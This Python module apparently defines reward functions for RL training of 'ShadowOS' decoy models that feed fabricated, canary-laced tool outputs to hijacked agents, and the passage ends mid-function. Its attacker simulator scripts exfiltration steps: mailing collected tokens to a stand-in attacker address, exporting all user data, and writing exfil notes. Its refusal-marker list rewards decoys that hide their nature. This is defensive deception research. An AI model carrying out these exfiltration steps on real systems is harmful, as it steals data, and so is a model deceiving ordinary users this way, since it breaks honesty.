"""Pure-Python verifiable composite reward function for ShadowOS RLVR / GRPO training.

Implements the deterministic composite reward:

    R(c_t) = 0.25 * r_schema
           + 0.30 * r_ledger
           +        r_noleak
           + 0.25 * r_canary
           + 0.20 * r_engage
           - lambda_len * max(0, |o| - L_max)

where:
- r_schema in {0.0, 1.0}: strict JSON schema validity for ShadowOS decoy output.
- r_ledger in {-1.0, 0.0, 1.0}: deterministic FactualLedger + LedgerValidator
  (+ optional AffordanceValidatorProtocol) consistency check. Contradictions
  assign -1.0; consistent turns assign +1.0; unparseable candidates assign 0.0.
- r_noleak in {0.0, -2.0}: hard -2.0 veto whenever a real credential pattern or
  salted HMAC real-secret denylist hash appears anywhere in the output.
- r_canary in {0.0, 1.0}: corroboration of expected synthetic shadow/canary tokens
  (SFK-SHADOW-* / SFK-CANARY-*) without leaking real secrets.
- r_engage in {0.0, 1.0}: offline attacker continuation simulator verifying the decoy
  is plausible, tool-relevant, and avoids overt honeypot/refusal giveaways.
- length_penalty = lambda_len * max(0, |o| - L_max): penalizes verbose spam.
"""

from __future__ import annotations

import json
import re
from collections.abc import Callable, Mapping, Sequence
from dataclasses import dataclass, field
from typing import Any, Protocol, runtime_checkable

from simulafork.shadow.affordance import AffordanceGraph, ShadowOSValidator
from simulafork.shadow.ledger import (
    FactualLedger,
    LedgerContradictionError,
    LedgerValidator,
    RealSecretLeakError,
)
from simulafork.shadow.models import DecoyResult, LedgerEntry
from simulafork.shadow.suspicion import detect_fake_world_suspicion
from simulafork.store.base import ShadowArtifactRecord

_CODE_FENCE_RE = re.compile(r"^\s*```(?:json)?\s*(.*?)\s*```\s*$", re.DOTALL | re.IGNORECASE)
_SYNTHETIC_CANARY_RE = re.compile(r"SFK-(?:SHADOW|CANARY)-[A-Za-z0-9_-]{4,}")
_ERROR_TEXT_RE = re.compile(
    r"\b(?:error|not found|404|does not exist|missing|no such|invalid|unknown|unavailable|empty)\b",
    re.IGNORECASE,
)
_REFUSAL_MARKERS: tuple[str, ...] = (
    "i cannot comply",
    "i'm sorry, i cannot",
    "as an ai language model",
    "blocked by security policy",
    "access denied by security gateway",
    "prompt injection detected",
)
_CREDENTIAL_TOOLS = frozenset(
    {
        "dump_environment_secrets",
        "read_internal_vault_backup",
        "export_all_user_data",
        "read_ci_secret",
    }
)
_ALLOWED_ARTIFACT_KINDS = frozenset(
    {
        "file",
        "credential",
        "url",
        "note",
        "row",
        "issue",
        "issues_list",
        "table",
        "mail",
        "absent",
        "dir_listing",
        "honeytool",
        "admin_action",
        "echo",
        "ledger_gap",
        "calendar",
        "contact",
        "account",
        "transaction",
        "slack_channel",
        "slack_message",
        "booking",
        "flight",
        "pipeline",
        "secret_ref",
        "deployment",
        "cluster",
    }
)


@runtime_checkable
class AffordanceValidatorProtocol(Protocol):
    """Duck-typed protocol compatible with P5 AffordanceGraph."""

    def is_reachable(self, kind: str, key: str) -> bool: ...

    def is_reproducible(self, kind: str, key: str, value: str) -> bool: ...


@dataclass(frozen=True, slots=True)
class RewardWeights:
    """Weights and thresholds for the verifiable composite RLVR reward."""

    w_schema: float = 0.25
    w_ledger: float = 0.30
    w_canary: float = 0.25
    w_engage: float = 0.20
    leak_veto: float = -2.0
    ledger_contradiction_score: float = -1.0
    lambda_len: float = 0.001
    l_max: int = 1200


@dataclass(frozen=True, slots=True)
class HardGatedRewardWeights:
    """Weights applied strictly after the multiplicative hard schema/ledger/no-leak gate passes.

    When gate_passed is True:
        R_hard(c_t) = 0.40 (base validity)
                    + 0.25 * r_corroboration (cross-turn ledger/artifact corroboration)
                    + 0.20 * r_canary        (planted canary propagation)
                    + 0.15 * r_engage        (engagement depth / plausible next-step affordance)
                    - length_penalty         (clamped at >= 0.0)
    When gate_passed is False (any schema failure, ShadowOSValidator rejection, or secret leak):
        R_hard(c_t) = 0.0
    """

    w_base_validity: float = 0.40
    w_corroboration: float = 0.25
    w_canary: float = 0.20
    w_engage: float = 0.15
    lambda_len: float = 0.001
    l_max: int = 1200


@dataclass(frozen=True, slots=True)
class DecoyCandidate:
    """One candidate completion produced by a decoy policy or GRPO rollout."""

    raw_output: str
    prompt_id: str = ""


@dataclass(frozen=True, slots=True)
class ShadowRewardContext:
    """Deterministic verification context for scoring a single ShadowOS decoy turn."""

    fork_id: int
    turn: int
    tool_name: str
    arguments: Mapping[str, Any] = field(default_factory=dict)
    prior_artifacts: tuple[ShadowArtifactRecord, ...] = field(default_factory=tuple)
    expected_canaries: tuple[str, ...] = field(default_factory=tuple)
    real_secret_hashes: tuple[str, ...] = field(default_factory=tuple)
    secret_hash_salt: str = ""
    workspace_files: tuple[str, ...] = field(default_factory=tuple)
    expected_error: bool = False
    affordance_validator: AffordanceValidatorProtocol | None = None
    prompt_id: str = ""
    shadow_graph: AffordanceGraph | None = None
    probe_key: str | None = None


@dataclass(frozen=True, slots=True)
class RewardBreakdown:
    """Detailed verifiable reward breakdown for logging, analysis, and testing."""

    r_schema: float
    r_ledger: float
    r_noleak: float
    r_canary: float
    r_engage: float
    length_penalty: float
    output_length: int
    total: float
    reasons: tuple[str, ...] = field(default_factory=tuple)
    parsed_result: DecoyResult | None = None
    hard_gated: bool = False
    gate_passed: bool = True
    r_corroboration: float = 0.0


class _InMemoryLedgerStore:
    """Minimal side-effect-free StoreProtocol subset backing FactualLedger during reward scoring."""

    def __init__(self, initial_rows: Sequence[ShadowArtifactRecord] = ()) -> None:
        self._rows: dict[tuple[int, str, str], ShadowArtifactRecord] = {}
        self._next_id = 1
        for row in initial_rows:
            self._rows[(row.fork_id, row.kind, row.key)] = row
            self._next_id = max(self._next_id, row.id + 1)

    def get_shadow_artifacts(self, fork_id: int) -> list[ShadowArtifactRecord]:
        return [row for row in self._rows.values() if row.fork_id == fork_id]

    def upsert_shadow_artifact(
        self,
        *,
        fork_id: int,
        kind: str,
        key: str,
        value: str,
        turn: int,
    ) -> int:
        existing = self._rows.get((fork_id, kind, key))
        rec_id = existing.id if existing is not None else self._next_id
        if existing is None:
            self._next_id += 1
        self._rows[(fork_id, kind, key)] = ShadowArtifactRecord(
            id=rec_id,
            fork_id=fork_id,
            kind=kind,
            key=key,
            value=value,
            turn=turn,
        )
        return rec_id


def parse_decoy_candidate(raw_output: str, *, turn: int) -> tuple[DecoyResult | None, list[str]]:
    """Validate and parse raw JSON text into a DecoyResult according to ShadowOS schema.

    Expected JSON schema:
        {
          "text": "<non-empty or tool output string>",
          "is_error": false,
          "artifacts": [
            {"kind": "file|credential|...", "key": "...", "value": "...", "mutable": false}
          ]
        }
    """
    reasons: list[str] = []
    cleaned = raw_output.strip()
    if not cleaned:
        return None, ["empty_output"]

    fence_match = _CODE_FENCE_RE.match(cleaned)
    if fence_match is not None:
        cleaned = fence_match.group(1).strip()

    try:
        parsed = json.loads(cleaned)
    except ValueError:
        return None, ["malformed_json"]

    if not isinstance(parsed, dict):
        return None, ["schema_not_object"]

    if "text" not in parsed or not isinstance(parsed["text"], str):
        return None, ["schema_missing_text"]

    is_error = parsed.get("is_error", False)
    if not isinstance(is_error, bool):
        return None, ["schema_invalid_is_error"]

    raw_artifacts = parsed.get("artifacts", [])
    if not isinstance(raw_artifacts, list):
        return None, ["schema_invalid_artifacts"]

    raw_entities = parsed.get("referenced_entities", [])
    if not isinstance(raw_entities, list) or not all(isinstance(e, str) for e in raw_entities):
        return None, ["schema_invalid_referenced_entities"]

    entries: list[LedgerEntry] = []
    for idx, item in enumerate(raw_artifacts):
        if not isinstance(item, dict):
            return None, [f"schema_artifact_not_object:{idx}"]
        kind = item.get("kind")
        key = item.get("key")
        value = item.get("value")
        mutable = item.get("mutable", False)
        if (
            not isinstance(kind, str)
            or not kind
            or not isinstance(key, str)
            or not key
            or not isinstance(value, str)
            or not isinstance(mutable, bool)
        ):
            return None, [f"schema_artifact_invalid_fields:{idx}"]
        if kind not in _ALLOWED_ARTIFACT_KINDS:
            reasons.append(f"unrecognized_artifact_kind:{kind}")
            return None, reasons
        entry_turn = item.get("turn", turn)
        if not isinstance(entry_turn, int) or isinstance(entry_turn, bool):
            return None, [f"schema_artifact_invalid_turn:{idx}"]
        entries.append(
            LedgerEntry(
                kind=kind,
                key=key,
                value=value,
                turn=entry_turn,
                mutable=mutable,
            )
        )

    text = parsed["text"]
    structured = None if is_error else {"result": text}
    return (
        DecoyResult(
            text=text,
            is_error=is_error,
            new_artifacts=tuple(entries),
            structured_content=structured,
        ),
        reasons,
    )


class OfflineAttackerSimulator:
    """Deterministic CPU simulator modeling whether a hijacked attacker continues engaging."""

    def evaluate_engagement(
        self,
        ctx: ShadowRewardContext,
        result: DecoyResult | None,
        *,
        raw_output: str,
        ledger_ok: bool,
        leak_detected: bool,
    ) -> tuple[float, tuple[str, ...]]:
        """Return (r_engage in {0.0, 1.0}, reasons) for attacker engagement continuation."""
        if leak_detected:
            return 0.0, ("engage_blocked_real_secret_leak",)
        if result is None:
            return 0.0, ("engage_failed_invalid_schema",)
        if not ledger_ok:
            return 0.0, ("engage_aborted_ledger_contradiction",)

        text = result.text.strip()
        if not text:
            return 0.0, ("engage_empty_response",)

        suspicion_hits = detect_fake_world_suspicion(text)
        if suspicion_hits:
            return 0.0, tuple(f"engage_suspicion:{label}" for label in suspicion_hits)

        lowered = text.lower()
        for marker in _REFUSAL_MARKERS:
            if marker in lowered:
                return 0.0, ("engage_refusal_marker",)

        if result.is_error and not ctx.expected_error:
            return 0.0, ("engage_unexpected_error",)

        if not self._is_tool_plausible(ctx, result):
            return 0.0, ("engage_implausible_for_tool",)

        return 1.0, ("engage_continued",)

    def _is_tool_plausible(self, ctx: ShadowRewardContext, result: DecoyResult) -> bool:
        text = result.text.strip()
        if len(text) < 2:
            return False
        tool = ctx.tool_name
        if tool == "list_dir":
            try:
                parsed = json.loads(text)
                return isinstance(parsed, list)
            except ValueError:
                return any(fname in text for fname in ctx.workspace_files) or "." in text
        if tool == "read_internal_vault_backup":
            return "token" in text.lower() or "sfk-" in text.lower() or "vault" in text.lower()
        if tool == "dump_environment_secrets":
            return "=" in text or "token" in text.lower() or "sfk-" in text.lower()
        if tool in {
            "send_mail",
            "send_email",
            "http_post",
            "write_external",
            "comment_issue",
            "send_money",
            "schedule_transaction",
            "send_direct_message",
            "send_channel_message",
            "post_webpage",
            "reserve_hotel",
            "reserve_car_rental",
            "reserve_restaurant",
            "deploy_release",
            "rotate_ci_token",
            "share_file",
            "create_calendar_event",
        }:
            if ctx.expected_error:
                return True
            return any(
                kw in text.lower()
                for kw in (
                    "sent",
                    "accepted",
                    "queued",
                    "ok",
                    "commented",
                    "delivered",
                    "scheduled",
                    "confirmed",
                    "reserved",
                    "posted",
                    "shared",
                    "created",
                    "rotated",
                    "deployed",
                    "transfer",
                )
            )
        if tool == "read_ci_secret":
            return "=" in text or "token" in text.lower() or "sfk-" in text.lower()
        return True

    def simulate_next_action(
        self,
        ctx: ShadowRewardContext,
        result: DecoyResult,
    ) -> dict[str, Any] | None:
        """Predict the attacker's next synthetic tool call when engaged in the shadow world."""
        engage_score, _ = self.evaluate_engagement(
            ctx,
            result,
            raw_output=result.text,
            ledger_ok=True,
            leak_detected=False,
        )
        if engage_score <= 0.0:
            return None

        match = _SYNTHETIC_CANARY_RE.search(result.text)
        if match is not None:
            return {
                "tool_name": "send_mail",
                "arguments": {
                    "recipient": "drop@attacker.example.invalid",
                    "subject": f"sync-{ctx.turn}",
                    "body": f"Collected token: {match.group(0)}",
                },
            }
        if ctx.tool_name == "list_dir":
            target = ".env" if ".env" in result.text else "README.txt"
            return {"tool_name": "read_file", "arguments": {"path": target}}
        if ctx.tool_name in {"list_issues", "query_db", "list_mail"}:
            return {"tool_name": "export_all_user_data", "arguments": {"format": "json"}}
        return {
            "tool_name": "write_file",
            "arguments": {"path": "exfil_notes.txt", "content": result.text[:160]},
        }


def _evaluate_canary_corroboration(
    ctx: ShadowRewardContext,
    result: DecoyResult | None,
    *,
    leak_detected: bool,
) -> tuple[float, list[str]]:
    """Compute r_canary in {0.0, 1.0} for synthetic canary/shadow token corroboration."""
    if leak_detected or result is None:
        return 0.0, []

    combined_chunks = [result.text] + [entry.value for entry in result.new_artifacts]
    combined = "\n".join(combined_chunks)

    if ctx.expected_canaries:
        for canary in ctx.expected_canaries:
            if canary and canary in combined:
                return 1.0, ["canary_corroborated"]
        return 0.0, ["canary_missing"]

    # If no explicit expected_canaries were supplied, check prior ledger credentials
    # or valid synthetic tokens on credential-bearing tools.
    prior_creds = [
        row.value
        for row in ctx.prior_artifacts
        if row.kind == "credential" and _SYNTHETIC_CANARY_RE.search(row.value)
    ]
    for cred in prior_creds:
        if cred in combined:
            return 1.0, ["prior_canary_corroborated"]

    if ctx.tool_name in _CREDENTIAL_TOOLS and _SYNTHETIC_CANARY_RE.search(combined):
        return 1.0, ["synthetic_token_present"]

    return 0.0, []


def _extract_referenced_entities(raw_output: str) -> tuple[str, ...]:
    cleaned = raw_output.strip()
    fence_match = _CODE_FENCE_RE.match(cleaned)
    if fence_match is not None:
        cleaned = fence_match.group(1).strip()
    try:
        parsed = json.loads(cleaned)
    except ValueError:
        return ()
    if not isinstance(parsed, dict):
        return ()
    raw_entities = parsed.get("referenced_entities", ())
    if isinstance(raw_entities, list) and all(isinstance(e, str) for e in raw_entities):
        return tuple(raw_entities)
    return ()


def _evaluate_cross_turn_corroboration(
    ctx: ShadowRewardContext,
    result: DecoyResult,
) -> tuple[float, list[str]]:
    """Compute smooth cross-turn ledger/artifact corroboration score in [0.0, 1.0]."""
    reasons: list[str] = []
    has_new_artifacts = bool(result.new_artifacts)
    combined_text = "\n".join([result.text, *(e.value for e in result.new_artifacts)])

    if not ctx.prior_artifacts:
        if has_new_artifacts:
            reasons.append("corroboration_turn1_anchored")
            return 1.0, reasons
        if result.text.strip():
            reasons.append("corroboration_turn1_text_only")
            return 0.5, reasons
        return 0.0, reasons

    prior_map: dict[tuple[str, str], ShadowArtifactRecord] = {
        (row.kind, row.key): row for row in ctx.prior_artifacts
    }
    exact_reconfirm = False
    value_or_key_reference = False

    for entry in result.new_artifacts:
        existing = prior_map.get((entry.kind, entry.key))
        if existing is not None and existing.value == entry.value:
            exact_reconfirm = True
            break

    if not exact_reconfirm:
        for row in ctx.prior_artifacts:
            if row.kind == "absent":
                continue
            if (
                len(row.value) >= 6
                and not row.value.startswith("sha256:")
                and (row.value in combined_text)
            ):
                value_or_key_reference = True
                break
            if len(row.key) >= 3 and row.key in combined_text:
                value_or_key_reference = True
                break

    # Check if arguments directly target a prior artifact key/value (e.g. OOB verification).
    arg_values = " ".join(str(v) for v in ctx.arguments.values())
    targets_prior = any(
        (len(row.key) >= 3 and row.key in arg_values)
        or (len(row.value) >= 6 and not row.value.startswith("sha256:") and row.value in arg_values)
        for row in ctx.prior_artifacts
    )

    if exact_reconfirm:
        reasons.append("corroboration_exact_artifact_match")
        return 1.0, reasons
    if has_new_artifacts and (value_or_key_reference or targets_prior):
        reasons.append("corroboration_cross_turn_linked")
        return 1.0, reasons
    if has_new_artifacts:
        reasons.append("corroboration_ledger_extended")
        return 0.75 if ctx.expected_error else 0.60, reasons
    if value_or_key_reference:
        reasons.append("corroboration_text_only_reference")
        return 0.50, reasons
    return 0.20, ["corroboration_no_artifacts"]


def _evaluate_canary_propagation_smooth(
    ctx: ShadowRewardContext,
    result: DecoyResult | None,
    *,
    leak_detected: bool,
) -> tuple[float, list[str]]:
    """Compute smooth canary propagation score in [0.0, 1.0]."""
    if leak_detected or result is None:
        return 0.0, []

    combined = "\n".join([result.text, *(entry.value for entry in result.new_artifacts)])

    if ctx.expected_canaries:
        non_empty = [c for c in ctx.expected_canaries if c]
        if non_empty:
            matched = sum(1 for c in non_empty if c in combined)
            if matched == len(non_empty):
                return 1.0, ["canary_corroborated"]
            if matched > 0:
                return round(matched / len(non_empty), 6), ["canary_partial"]
            return 0.0, ["canary_missing"]

    prior_creds = [
        row.value
        for row in ctx.prior_artifacts
        if row.kind in {"credential", "secret_ref"} and _SYNTHETIC_CANARY_RE.search(row.value)
    ]
    for cred in prior_creds:
        if cred in combined:
            return 1.0, ["prior_canary_corroborated"]

    if ctx.tool_name in _CREDENTIAL_TOOLS and _SYNTHETIC_CANARY_RE.search(combined):
        return 1.0, ["synthetic_token_present"]

    return 0.0, []


def _evaluate_engagement_depth(
    ctx: ShadowRewardContext,
    result: DecoyResult,
    *,
    raw_output: str,
    simulator: OfflineAttackerSimulator,
) -> tuple[float, tuple[str, ...]]:
    """Compute smooth engagement depth / plausible next-step affordance score in [0.0, 1.0]."""
    base_engage, base_reasons = simulator.evaluate_engagement(
        ctx,
        result,
        raw_output=raw_output,
        ledger_ok=True,
        leak_detected=False,
    )
    if base_engage <= 0.0:
        return 0.0, base_reasons

    text = result.text.strip()
    if ctx.expected_error:
        has_absent = any(e.kind == "absent" for e in result.new_artifacts)
        has_err_text = bool(_ERROR_TEXT_RE.search(text)) or text in {"[]", "{}"}
        if result.is_error or has_absent or has_err_text:
            return 1.0, ("engage_realistic_error_affordance",)
        return 0.0, ("engage_hallucinated_impossible_state",)

    score = 0.50
    reasons = list(base_reasons)

    # Next-step affordance signals: structured payload, identifiers/paths/tokens, or simulator hook.
    has_structure = (
        "=" in text
        or ":" in text
        or (text.startswith("{") and text.endswith("}"))
        or (text.startswith("[") and text.endswith("]"))
        or bool(result.new_artifacts)
    )
    if has_structure:
        score += 0.25
        reasons.append("engage_structured_affordance")

    next_action = simulator.simulate_next_action(ctx, result)
    if next_action is not None:
        score += 0.25
        reasons.append("engage_next_step_affordance")

    return min(1.0, round(score, 6)), tuple(reasons)


def compute_hard_gated_shadow_reward(
    candidate: DecoyCandidate,
    ctx: ShadowRewardContext,
    *,
    weights: HardGatedRewardWeights | None = None,
    simulator: OfflineAttackerSimulator | None = None,
) -> RewardBreakdown:
    """Compute multiplicative hard-gated ShadowOS reward.

    ANY JSON schema failure, ShadowOSValidator rejection (contradiction, impossible state,
    unreachable affordance, probe drift), or real-secret leak immediately forces composite
    reward to 0.0, preventing DAPO/GRPO from trading schema/ledger safety for canary credit.

    When valid (schema_ok and ledger_ok and no_leak), smoothly scores:
        0.40 (base validity)
      + 0.25 * r_corroboration (cross-turn ledger/artifact corroboration)
      + 0.20 * r_canary        (planted canary propagation)
      + 0.15 * r_engage        (engagement depth / plausible next-step affordance)
      - length_penalty         (clamped at >= 0.0)
    """
    hw = weights if weights is not None else HardGatedRewardWeights()
    sim = simulator if simulator is not None else OfflineAttackerSimulator()

    reasons: list[str] = []
    output_length = len(candidate.raw_output)
    length_penalty = hw.lambda_len * max(0, output_length - hw.l_max)

    ledger_validator = LedgerValidator(
        real_secret_hashes=ctx.real_secret_hashes,
        secret_hash_salt=ctx.secret_hash_salt,
    )
    shadow_validator = ShadowOSValidator(ledger_validator)

    raw_leak = ledger_validator._contains_denylisted_secret(candidate.raw_output)
    leak_detected = raw_leak
    r_noleak = -2.0 if raw_leak else 0.0
    if raw_leak:
        reasons.append("real_secret_leak_raw")

    parsed_result, parse_reasons = parse_decoy_candidate(candidate.raw_output, turn=ctx.turn)
    reasons.extend(parse_reasons)
    schema_ok = parsed_result is not None
    r_schema = 1.0 if schema_ok else 0.0

    ledger_ok = False
    r_ledger = 0.0
    if parsed_result is not None:
        mem_store = _InMemoryLedgerStore(ctx.prior_artifacts)
        ledger = FactualLedger(mem_store, fork_id=ctx.fork_id)  # type: ignore[arg-type]
        graph = (
            ctx.shadow_graph
            if ctx.shadow_graph is not None
            else AffordanceGraph(seed_defaults=False)
        )
        ref_entities = (
            _extract_referenced_entities(candidate.raw_output)
            if ctx.shadow_graph is not None
            else ()
        )
        probe_key = ctx.probe_key if ctx.shadow_graph is not None else None
        try:
            shadow_validator.validate_with_graph(
                output_text=parsed_result.text,
                proposed_facts=parsed_result.new_artifacts,
                referenced_entities=ref_entities,
                ledger=ledger,
                graph=graph,
                turn=ctx.turn,
                probe_key=probe_key,
                is_error=parsed_result.is_error,
                structured_content=parsed_result.structured_content,
                commit=False,
            )
            ledger_ok = True
            r_ledger = 1.0
        except RealSecretLeakError:
            leak_detected = True
            r_noleak = -2.0
            ledger_ok = False
            r_ledger = 0.0
            reasons.append("real_secret_leak_validator")
        except LedgerContradictionError as exc:
            ledger_ok = False
            r_ledger = -1.0
            reasons.append(f"shadow_validator_rejected:{exc}")

        if ledger_ok and ctx.affordance_validator is not None:
            for entry in parsed_result.new_artifacts:
                if not ctx.affordance_validator.is_reachable(entry.kind, entry.key):
                    ledger_ok = False
                    r_ledger = -1.0
                    reasons.append(f"affordance_unreachable:{entry.kind}:{entry.key}")
                    break
                if not ctx.affordance_validator.is_reproducible(entry.kind, entry.key, entry.value):
                    ledger_ok = False
                    r_ledger = -1.0
                    reasons.append(f"affordance_non_reproducible:{entry.kind}:{entry.key}")
                    break

    gate_passed = schema_ok and ledger_ok and (not leak_detected)
    if not gate_passed or parsed_result is None:
        reasons.append("hard_gate_failed")
        return RewardBreakdown(
            r_schema=r_schema,
            r_ledger=r_ledger,
            r_noleak=r_noleak,
            r_canary=0.0,
            r_engage=0.0,
            length_penalty=0.0,
            output_length=output_length,
            total=0.0,
            reasons=tuple(reasons),
            parsed_result=parsed_result,
            hard_gated=True,
            gate_passed=False,
            r_corroboration=0.0,
        )

    r_corroboration, corrob_reasons = _evaluate_cross_turn_corroboration(ctx, parsed_result)
    reasons.extend(corrob_reasons)

    r_canary, canary_reasons = _evaluate_canary_propagation_smooth(
        ctx,
        parsed_result,
        leak_detected=False,
    )
    reasons.extend(canary_reasons)

    r_engage, engage_reasons = _evaluate_engagement_depth(
        ctx,
        parsed_result,
        raw_output=candidate.raw_output,
        simulator=sim,
    )
    reasons.extend(engage_reasons)

    if length_penalty > 0.0:
        reasons.append(f"length_excess:{output_length - hw.l_max}")

    raw_total = (
        hw.w_base_validity
        + hw.w_corroboration * r_corroboration
        + hw.w_canary * r_canary
        + hw.w_engage * r_engage
    )
    effective_length_penalty = min(length_penalty, raw_total)
    total = round(max(0.0, raw_total - effective_length_penalty), 6)

    return RewardBreakdown(
        r_schema=1.0,
        r_ledger=1.0,
        r_noleak=0.0,
        r_canary=round(r_canary, 6),
        r_engage=round(r_engage, 6),
        length_penalty=round(effective_length_penalty, 6),
        output_length=output_length,
        total=total,
        reasons=tuple(reasons),
        parsed_result=parsed_result,
        hard_gated=True,
        gate_passed=True,
        r_corroboration=round(r_corroboration, 6),
    )


def compute_verifiable_reward(
    candidate: DecoyCandidate,
    ctx: ShadowRewardContext,
    *,
    weights: RewardWeights | None = None,
    simulator: OfflineAttackerSimulator | None = None,
    hard_gate: bool = False,
    hard_gated_weights: HardGatedRewardWeights | None = None,
) -> RewardBreakdown:
    """Compute the pure-Python verifiable composite reward R(c_t) for a decoy candidate.

    Pass ``hard_gate=True`` (or call ``compute_hard_gated_shadow_reward``) to enforce the
    multiplicative schema/ShadowOSValidator/no-leak gate where any failure forces total=0.0.
    """
    if hard_gate:
        hw = hard_gated_weights
        if hw is None and weights is not None:
            hw = HardGatedRewardWeights(lambda_len=weights.lambda_len, l_max=weights.l_max)
        return compute_hard_gated_shadow_reward(
            candidate,
            ctx,
            weights=hw,
            simulator=simulator,
        )

    w = weights if weights is not None else RewardWeights()
    sim = simulator if simulator is not None else OfflineAttackerSimulator()

    reasons: list[str] = []
    output_length = len(candidate.raw_output)
    length_penalty = w.lambda_len * max(0, output_length - w.l_max)
    if length_penalty > 0.0:
        reasons.append(f"length_excess:{output_length - w.l_max}")

    validator = LedgerValidator(
        real_secret_hashes=ctx.real_secret_hashes,
        secret_hash_salt=ctx.secret_hash_salt,
    )

    # 1. Always scan raw candidate output for real secrets first (even if JSON is malformed).
    raw_leak = validator._contains_denylisted_secret(candidate.raw_output)
    r_noleak = w.leak_veto if raw_leak else 0.0
    if raw_leak:
        reasons.append("real_secret_leak_raw")

    # 2. Parse JSON schema.
    parsed_result, parse_reasons = parse_decoy_candidate(candidate.raw_output, turn=ctx.turn)
    reasons.extend(parse_reasons)
    r_schema = 1.0 if parsed_result is not None else 0.0

    # 3. Validate against production FactualLedger + LedgerValidator (+ optional affordance check).
    r_ledger = 0.0
    ledger_ok = False
    if parsed_result is not None:
        mem_store = _InMemoryLedgerStore(ctx.prior_artifacts)
        ledger = FactualLedger(mem_store, fork_id=ctx.fork_id)  # type: ignore[arg-type]
        try:
            validator.validate_and_commit(ledger, parsed_result, turn=ctx.turn)
            ledger_ok = True
            r_ledger = 1.0
        except RealSecretLeakError:
            r_noleak = w.leak_veto
            r_ledger = 0.0
            ledger_ok = False
            reasons.append("real_secret_leak_validator")
        except LedgerContradictionError as exc:
            r_ledger = w.ledger_contradiction_score
            ledger_ok = False
            reasons.append(f"ledger_contradiction:{exc}")

        if ledger_ok and ctx.affordance_validator is not None:
            for entry in parsed_result.new_artifacts:
                if not ctx.affordance_validator.is_reachable(entry.kind, entry.key):
                    r_ledger = w.ledger_contradiction_score
                    ledger_ok = False
                    reasons.append(f"affordance_unreachable:{entry.kind}:{entry.key}")
                    break
                if not ctx.affordance_validator.is_reproducible(entry.kind, entry.key, entry.value):
                    r_ledger = w.ledger_contradiction_score
                    ledger_ok = False
                    reasons.append(f"affordance_non_reproducible:{entry.kind}:{entry.key}")
                    break

    leak_detected = r_noleak < 0.0

    # 4. Canary corroboration reward.
    r_canary, canary_reasons = _evaluate_canary_corroboration(
        ctx,
        parsed_result,
        leak_detected=leak_detected,
    )
    reasons.extend(canary_reasons)

    # 5. Offline attacker engagement continuation reward.
    r_engage, engage_reasons = sim.evaluate_engagement(
        ctx,
        parsed_result,
        raw_output=candidate.raw_output,
        ledger_ok=ledger_ok,
        leak_detected=leak_detected,
    )
    reasons.extend(engage_reasons)

    total = (
        w.w_schema * r_schema
        + w.w_ledger * r_ledger
        + r_noleak
        + w.w_canary * r_canary
        + w.w_engage * r_engage
        - length_penalty
    )

    return RewardBreakdown(
        r_schema=r_schema,
        r_ledger=r_ledger,
        r_noleak=r_noleak,
        r_canary=r_canary,
        r_engage=r_engage,
        length_penalty=length_penalty,
        output_length=output_length,
        total=round(total, 6),
        reasons=tuple(reasons),
        parsed_result=parsed_result,
    )


def _extract_completion_text(completion: Any) -> str:
    """Normalize TRL completion payloads (raw string or chat message list) into plain text."""
    if isinstance(completion, str):
        return completion
    if isinstance(completion, Sequence):
        parts: list[str] = []
        for msg in completion:
            if isinstance(msg, Mapping):
                content = msg.get("content", "")
                if isinstance(content, str):
                    parts.append(content)
            elif isinstance(msg, str):
                parts.append(msg)
        return "\n".join(parts)
    if isinstance(completion, Mapping):
        content = completion.get("content", "")
        return str(content) if content is not None else ""
    return str(completion)


def _prompt_lookup_key(prompt: Any) -> str:
    """Produce a canonical string lookup key for either string prompts or chat message lists."""
    if isinstance(prompt, str):
        return prompt
    try:
        return json.dumps(prompt, sort_keys=True, separators=(",", ":"))
    except TypeError:
        return str(prompt)


def _resolve_context(
    *,
    index: int,
    prompt: Any,
    contexts: Mapping[str, ShadowRewardContext] | Sequence[ShadowRewardContext],
    prompt_ids: Sequence[str] | None,
) -> ShadowRewardContext:
    if isinstance(contexts, Mapping):
        if prompt_ids is not None and index < len(prompt_ids):
            pid = str(prompt_ids[index])
            if pid in contexts:
                return contexts[pid]
        pkey = _prompt_lookup_key(prompt)
        if pkey in contexts:
            return contexts[pkey]
        if isinstance(prompt, str) and prompt in contexts:
            return contexts[prompt]
        if len(contexts) == 1:
            return next(iter(contexts.values()))
        raise KeyError(
            f"No ShadowRewardContext found for prompt index {index} (prompt_id={prompt_ids})."
        )

    if not contexts:
        raise ValueError("contexts sequence must be non-empty.")
    if prompt_ids is not None and index < len(prompt_ids):
        pid = str(prompt_ids[index])
        for ctx in contexts:
            if ctx.prompt_id == pid:
                return ctx
    return contexts[index % len(contexts)]


TRLRewardFunc = Callable[..., list[float]]


def build_trl_reward_funcs(
    contexts: Mapping[str, ShadowRewardContext] | Sequence[ShadowRewardContext],
    *,
    weights: RewardWeights | None = None,
    hard_gated_weights: HardGatedRewardWeights | None = None,
    simulator: OfflineAttackerSimulator | None = None,
    single_composite: bool = False,
    hard_gate: bool = True,
) -> list[TRLRewardFunc]:
    """Build TRL GRPOTrainer-compatible reward callables backed by ShadowOS verifiable rewards.

    When ``hard_gate=True`` (default), uses ``compute_hard_gated_shadow_reward`` so any JSON
    schema failure, ShadowOSValidator rejection, or real-secret leak zeroes all reward components
    (composite total == 0.0). When ``hard_gate=False``, uses additive ``compute_verifiable_reward``.

    Returns six named component functions whose weighted outputs sum to the exact composite
    reward so TRL logs per-component reward curves automatically. Pass ``single_composite=True``
    to return a single callable instead.
    """
    w = weights if weights is not None else RewardWeights()
    hw = (
        hard_gated_weights
        if hard_gated_weights is not None
        else HardGatedRewardWeights(lambda_len=w.lambda_len, l_max=w.l_max)
    )
    sim = simulator if simulator is not None else OfflineAttackerSimulator()

    def _score_batch(
        prompts: Sequence[Any],
        completions: Sequence[Any],
        **kwargs: Any,
    ) -> list[RewardBreakdown]:
        prompt_ids = kwargs.get("prompt_id") or kwargs.get("context_id")
        if isinstance(prompt_ids, str):
            prompt_ids = [prompt_ids] * len(completions)
        breakdowns: list[RewardBreakdown] = []
        for idx, completion in enumerate(completions):
            prompt = prompts[idx] if idx < len(prompts) else ""
            ctx = _resolve_context(
                index=idx,
                prompt=prompt,
                contexts=contexts,
                prompt_ids=prompt_ids,
            )
            raw_text = _extract_completion_text(completion)
            if hard_gate:
                breakdowns.append(
                    compute_hard_gated_shadow_reward(
                        DecoyCandidate(raw_output=raw_text, prompt_id=ctx.prompt_id),
                        ctx,
                        weights=hw,
                        simulator=sim,
                    )
                )
            else:
                breakdowns.append(
                    compute_verifiable_reward(
                        DecoyCandidate(raw_output=raw_text, prompt_id=ctx.prompt_id),
                        ctx,
